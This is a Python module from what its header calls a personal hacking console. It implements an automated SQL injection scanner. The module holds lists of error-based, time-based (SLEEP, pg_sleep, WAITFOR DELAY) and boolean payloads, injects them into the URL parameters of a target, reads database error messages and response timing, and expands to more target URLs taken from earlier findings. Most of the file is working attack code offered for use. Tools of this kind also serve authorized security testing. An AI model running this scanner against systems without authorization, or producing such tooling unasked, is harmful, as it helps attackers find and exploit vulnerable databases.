# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_sqli.py — REPLACE. Now expands targets from findings.
import urllib.parse
import re
import time
import json
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_sqli",
    "category": "web",
    "description": "SQLi probe — error, time, bool — auto-expands targets from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "DELAY": "0.4",
    "MODE": "all",
    "TIME_DELAY": "5",
    "EXPAND": "yes",        # auto-expand target from findings (ports, urls, paths)
}
REQUIRED = ["TARGET"]

SQL_ERRORS = re.compile(
    r"you have an error in your sql syntax|warning:\s*mysql|mysqli?_|"
    r"unclosed quotation mark|quoted string not properly terminated|"
    r"pg_query|postgresql.{0,40}error|sqlite3?::|sqlite_error|"
    r"sqlstate\[|odbc .{0,40}error|ora-\d{5}|syntax error at or near|"
    r"invalid query|mysql_num_rows|mysql_fetch|sql syntax.*error|"
    r"microsoft ole db provider|jdbc|nzsql|"
    r"system\.data\.sqlclient|sqlclient|"
    r"syntax error in query expression|"
    r"access database engine|unknown column|where clause|"
    r"unterminated quoted string|division by zero", re.I
)

ERROR_PAYLOADS = [
    "'", '"', "'--", "')", "' OR '1'='1", "' OR '1'='1'--",
    "1' AND '1'='2", "' UNION SELECT NULL--",
    "'; WAITFOR DELAY '0:0:5'--", "' AND SLEEP(5)--", "'||pg_sleep(5)--",
]

TIME_PAYLOADS = [
    ("' AND SLEEP({S})--", "mysql"),
    ("'; SELECT pg_sleep({S})--", "postgres"),
    ("'; WAITFOR DELAY '0:0:{S}'--", "mssql"),
]

BOOL_TRUE = "' AND '1'='1"
BOOL_FALSE = "' AND '1'='2"


def _csrf(body, cj):
    for pat in [
        r'data-csrf=["\']([^"\']+)["\']',
        r'name=["\']_token["\'][^>]*value=["\']([^"\']+)["\']',
        r'name=["\']csrfmiddlewaretoken["\'][^>]*value=["\']([^"\']+)["\']',
        r'<meta[^>]+name=["\']csrf-token["\'][^>]+content=["\']([^"\']+)["\']',
    ]:
        m = re.search(pat, body or "", re.I)
        if m:
            return m.group(1)
    for c in cj:
        if c.name.lower() == "xsrf-token":
            return urllib.parse.unquote(c.value)
    return ""


def _error_match(body):
    if not body:
        return None
    m = SQL_ERRORS.search(body)
    return m.group(0)[:80] if m else None


def _run_on_url(client, url, delay, mode, time_delay, findings):
    """Test one URL: GET params + form fields. Returns hit count."""
    hits = 0
    parsed = urllib.parse.urlparse(url)
    if not parsed.query:
        return 0
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))

    base_resp = client.get(url)
    base_error = _error_match(base_resp.body) if base_resp.ok else None

    for field in params:
        field_base = params[field][0] if params[field] else ""

        if mode in ("all", "error"):
            for payload, *_ in [(p,) for p in ERROR_PAYLOADS]:
                q = {k: (v[0] if v else "") for k, v in params.items()}
                q[field] = field_base + payload
                test_url = base_url + "?" + urllib.parse.urlencode(q)
                r = client.get(test_url)
                if not r.ok:
                    continue
                m = _error_match(r.body)
                if m and m != base_error:
                    found(f"SQLi error: param '{field}' payload {payload!r}  @ {url}")
                    warn(f"  error: {m}")
                    if findings:
                        findings.add_vuln({
                            "type": "sqli_error",
                            "url": test_url,
                            "param": field,
                            "detail": f"payload {payload!r} → {m}",
                        }, severity="HIGH")
                    hits += 1
                    break
                time.sleep(delay)

        def make_send(fname, fbase):
            def _send(payload):
                q = {k: (v[0] if v else "") for k, v in params.items()}
                q[fname] = fbase + payload
                return client.get(base_url + "?" + urllib.parse.urlencode(q))
            return _send

        send_fn = make_send(field, field_base)

        if mode in ("all", "time"):
            r0 = send_fn("wanda_baseline")
            if r0 and r0.ok:
                baseline = r0.elapsed
                for tpl, dbms in TIME_PAYLOADS:
                    payload = tpl.replace("{S}", str(time_delay))
                    r = send_fn(payload)
                    if not r or not r.ok:
                        continue
                    delta = r.elapsed - baseline
                    if delta >= time_delay * 0.7:
                        found(f"SQLi time-based: param '{field}' dbms={dbms} @ {url}")
                        if findings:
                            findings.add_vuln({
                                "type": "sqli_time_based",
                                "url": url,
                                "param": field,
                                "detail": f"dbms={dbms} delta={delta:.1f}s",
                            }, severity="HIGH")
                        hits += 1
                        break

        if mode in ("all", "bool"):
            r_t = send_fn(BOOL_TRUE)
            r_f = send_fn(BOOL_FALSE)
            if r_t.ok and r_f.ok:
                diff = abs(len(r_t.body) - len(r_f.body))
                if diff >= 20:
                    found(f"SQLi bool-based: param '{field}' diff={diff}B @ {url}")
                    if findings:
                        findings.add_vuln({
                            "type": "sqli_bool_based",
                            "url": url,
                            "param": field,
                            "detail": f"true={len(r_t.body)}B false={len(r_f.body)}B",
                        }, severity="HIGH")
                    hits += 1

    return hits


def run(options, findings=None):
    given = options["TARGET"].strip()
    delay = float(options.get("DELAY", "0.4"))
    mode = options.get("MODE", "all").lower()
    time_delay = int(options.get("TIME_DELAY", "5"))
    expand = options.get("EXPAND", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("SQL INJECTION PROBE")
    info(f"Input target: {given}")

    if expand and findings:
        targets = findings.expand_targets(given, mode="urls")
        # filter to URLs that have query strings — SQLi needs params
        targets_with_params = [u for u in targets if "?" in u]
        info(f"findings expansion: {len(targets)} URLs, {len(targets_with_params)} with params")
        if targets_with_params:
            # show top few
            for u in targets_with_params[:5]:
                info(f"  → {u}")
            if len(targets_with_params) > 5:
                info(f"  ... +{len(targets_with_params) - 5} more")
            targets = targets_with_params
        elif targets:
            # no params discovered — still test given URL directly
            info("no param-bearing URLs found in findings — testing given URL directly")
            targets = [given]
        else:
            targets = [given]
    else:
        targets = [given]

    info(f"Mode: {mode}  |  delay: {delay}s  |  {len(targets)} target(s)")
    divider()

    total_hits = 0
    for i, url in enumerate(targets, 1):
        info(f"[{i}/{len(targets)}] {url}")
        try:
            hits = _run_on_url(client, url, delay, mode, time_delay, findings)
            total_hits += hits
        except KeyboardInterrupt:
            warn("interrupted")
            break
        except Exception as e:
            warn(f"  error: {e}")

    divider()
    if total_hits:
        success(f"SQLi probe complete — {total_hits} finding(s) across {len(targets)} target(s)")
    else:
        info(f"SQLi probe complete — no SQLi in {len(targets)} target(s)")